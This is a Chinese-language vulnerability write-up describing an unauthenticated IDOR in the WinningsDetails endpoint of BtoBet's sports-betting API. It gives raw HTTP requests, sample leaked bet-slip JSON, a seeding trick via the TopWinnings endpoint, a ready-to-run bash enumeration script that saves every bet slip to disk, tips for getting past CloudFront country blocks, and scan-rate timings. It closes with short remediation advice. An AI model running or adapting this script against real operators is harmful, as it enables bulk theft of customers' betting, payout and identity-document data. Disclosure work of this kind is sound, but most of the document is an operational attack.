# BtoBet Sb.WebApi 7.5.0.71 — /rest/FEWHome/WinningsDetails 未鉴权 IDOR

## 一句话
`sports-core.<operator-domain>` 上 `FEWHome` 控制器的 `WinningsDetails` 没有挂任何鉴权（无 Token / 无 ExternalUserID / 无 X-API-Key），
并且直接用自增整数 `BetSlipGroupID` 查库 —— 真实 ID → 200 + 他人投注单全量 JSON；不存在 ID → 204 空体。
两者构成干净的只读存在性 oracle，ID 又近似稠密（连续段实测命中率≈100%），可逐号枚举全平台真实投注单。
同域 `TopWinnings` 匿名给出最近大额中奖票的真实 ID 与掩码用户名/派彩，正好当枚举起点并做「用户标识 ↔ 投注单」关联。

## 前置条件
1. 目标为 BtoBet 白标体育核心，主机名常见 `sports-core.<operator-domain>`（同族还有 `sports-api` / `sportsapix`），前置 AWS CloudFront，后端 Kestrel / `BtoBet.Sb.WebApi`（本条实测 7.5.0.71）。
2. 零账号、零 Cookie、零 Token、零 X-API-Key，直接 443。
3. 本机有系统代理时加 `--noproxy '*'`；证书链异常加 `-k`。
4. CloudFront 有国家封锁：被拦返回 **403 + 986B** 的 country block 页；偶发 **404 / 564B**。两者都要重试/换出口，不能当成"已修复"或"不存在"。
5. 请求间隔 0.4–1s 实测均可（0.4s 连续扫 12 个 ID 无封禁）。

## 请求 1 — 阳性样本（读他人投注单）
```
GET /rest/FEWHome/WinningsDetails?BetSlipGroupID=<REAL_INT>&Culture=en&IsFromDb=true HTTP/2
Host: sports-core.<operator-domain>
User-Agent: <UA>
```
回显形态（1461B 实例）：
```json
{"g":{"c":"2026-11-12T02:47:38Z","t":"BetSlip.Accumulator","st":"Won","cc":"SLE","p":true},
 "c":[{"c":"Combinations.2","cs":"Won","us":60000.0,"pw":130200.0,"w":130200.0,"o":2.17}],
 "i":[{"sn":"Basketball","tn":"NBA","mt":"Houston Rockets vs Golden State Warriors (47) - 115:108",
       "m":"Match Winner (Incl. OT)#1()","o":1.27,"s":"Won","sc":"115:108"},
      {"tn":"NBA","mt":"Portland Trail Blazers vs Oklahoma City Thunder (47) - 118:108","o":1.71,"s":"Won"}]}
```
字段：`g.st` 状态（Placed / Won / Lost）、`g.cc` 币种、`c[].us` 本金、`c[].pw` 潜在奖金、`c[].w` 实际派彩、`c[].o` 总赔率、`i[]` 赛事 / 玩法 / 赔率 / 结算。另一实例（Placed，MZN，9548B）还带非空客户证件号 `g.cid`。

## 请求 2 — 阴性对照（不存在 ID）
```
GET /rest/FEWHome/WinningsDetails?BetSlipGroupID=1234567890&Culture=en&IsFromDb=true
→ HTTP 204, Content-Length: 0    （重复 3 次一致）
```
`1 / 2 / 100 / 1000 / 12345678 / 999999999 / 2147483647` 全部 204。

## 请求 3 — ID 起点（TopWinnings，同样零鉴权）
```
GET /rest/FEWHome/TopWinnings?numItems=10&winLoadPeriod=1&timeOffset=0
→ HTTP 200 606B
[{"id":"552919122","u":"2****38201","s":"374.530000","d":"2026-11-12T15:05:25.387","p":"4689.140000","c":"SLE"},
 {"id":"552888273","u":"s****rod","s":"2247.190000","p":"4876.400000","c":"SLE"}]
```
`id` 就是 `BetSlipGroupID`，`u` 掩码用户名，`p` 派彩，`c` 币种 —— 「取 ID → 读全票」闭环；实测 552919122 / 552888273 / 552811300 均能在 WinningsDetails 一一取回。

## 请求 4 — 门禁对照（证明是 FEWHome 漏挂）
```
GET /rest/FEWBetSlip/HistoryDetails?BetSlipGroupID=<同一ID>&Culture=en&IsFromDb=true
→ HTTP 200 65B  "User not authenticated. Token and ExternalUserID headers mismatch/missing."
```
其它同族对照：
- `/rest/Agent/CreateAgent`、`/rest/Aspire/CreateUser`、`/rest/OnlineShop/SetPermissions`、`/rest/FreeBet/TriggerFreeBet` → 401 `{"Invalid X-API-Key!"}`
- `/rest/FEWPlayer/PlayerInfo`、`/rest/FEWBetSlip/*` → `User not authenticated`
- 自建账号 token（sub=85019）以 `Token` / `ExternalUserID` / `TokenType 0-4` / query / Cookie 多形态回打 → `Invalid Token or ExternalUserID`
→ 缺陷定位在 `FEWHome` 控制器级的 `[Authorize]` 缺失，而非全站无鉴权。

## 枚举
ID 稠密：连续段 `552000000–552000011` 共 12 个 ID（间隔 0.4s）→ 10 次 200 命中 + 2 次连接超时（重试同一 ID 即 200），命中率≈100%。
样本：`552000003` → MZN / Combinations.11 / 本金 30.0 / Lost；`552811300` → MZN / 16 项 / Won；
分散抽样 `546137924–552905633` 取 26 个 ID，24 个返回真实投注单（947B–27169B），
币种覆盖 SLE / MWK / MZN / XAF / XOF / CDF，状态 Lost / Won / Placed（含在途）；相邻 ID 都是各自独立真实票。

```bash
#!/usr/bin/env bash
# 用法: ./enum.sh sports-core.<operator-domain> 552888200 552888400 [间隔秒]
HOST="$1"; START="$2"; END="$3"; SLEEP="${4:-0.4}"
OUT="./betslips"; mkdir -p "$OUT"
for id in $(seq "$START" "$END"); do
  code=$(curl -sk --noproxy '*' --max-time 15 -o "$OUT/$id.json" -w '%{http_code}' \
    "https://$HOST/rest/FEWHome/WinningsDetails?BetSlipGroupID=$id&Culture=en&IsFromDb=true")
  if [ "$code" = "200" ]; then
    sz=$(wc -c < "$OUT/$id.json")
    [ "$sz" -gt 500 ] && echo "HIT  $id ${sz}B $(jq -r '.g|"\(.st)/\(.cc)"' "$OUT/$id.json" 2>/dev/null)"
  else
    rm -f "$OUT/$id.json"; echo "MISS $id ($code)"
  fi
  sleep "$SLEEP"
done
```

## 判据速查
| 观察 | 结论 |
|---|---|
| 200 + `application/json` + JSON 含 `g.st` / `c[].us` / `i[].o` | 真实投注单，访问控制验证读取成立 |
| 200 但对同一 ID 重复请求内容一致、且非本人票据 | IDOR（无对象归属校验） |
| 204 + Content-Length: 0 | 该 ID 不存在（干净 oracle） |
| 403 + 986B | CloudFront 国家封锁 → 换出口 IP 重试 |
| 404 + 564B 间歇 | 边缘抖动 → 重试 |
| 传输层超时 | 边缘抖动 → 重试同一 ID，勿计入空号 |
| `/rest/FEWBetSlip/HistoryDetails` 回 "User not authenticated..." | 门禁存在，反过来印证 FEWHome 是漏挂 |

## 失败常见原因
- 把 403/986B 当成"漏洞已修复" —— 实为国家封锁，换 IP。
- 扫的 ID 段全部 204 —— 区间空/出界，先用 TopWinnings 重取最新 ID 再 ±扫。
- 走本地 mitmproxy 未加 `--noproxy '*'`，落到不同 CloudFront 边缘拿到假阴性。
- 忘了 `Culture=en&IsFromDb=true`：缺参有时 400/404，按目标实际 swagger 里的必填项补。
- curl 无超时，个别连接卡住拖死脚本 —— 加 `--max-time 15` 并在超时后重试一次。

## 危害面
- 泄露：赛事、玩法与赔率、业务站点、本金、潜在奖金、实际派彩、下注时间、币种、状态（含在途 Placed）、**客户证件号**与掩码用户名。
- 与 TopWinnings 组合可形成 用户标识（掩码名）↔ 完整投注行为/资金数据 映射，按 ID 稠密序列可批量导出全平台记录。
- 只读：本条不含 `/rest/Alea/Cancel`、`/rest/Alea/Payout` 等资金写动作，未对真实 ID 调用。
- 受影响面：同一 BtoBet 白标核心服下多个国家品牌/币种共用同一 BETSLIP 主键序列，一次枚举即覆盖多市场。

## 修复建议
1. 对 `WinningsDetails` 等同族读接口强制会话 Token + ExternalUserID 绑定并校验投注单归属。
2. 生产环境关闭或鉴权 `/swagger/v1/swagger.json`、`/swagger/index.html`。
3. `BetSlipGroupID` 改用不可枚举标识（UUID/签名 code），网关侧限速与枚举告警。
4. `TopWinnings` 不返回可用于关联内部主键的真实 id。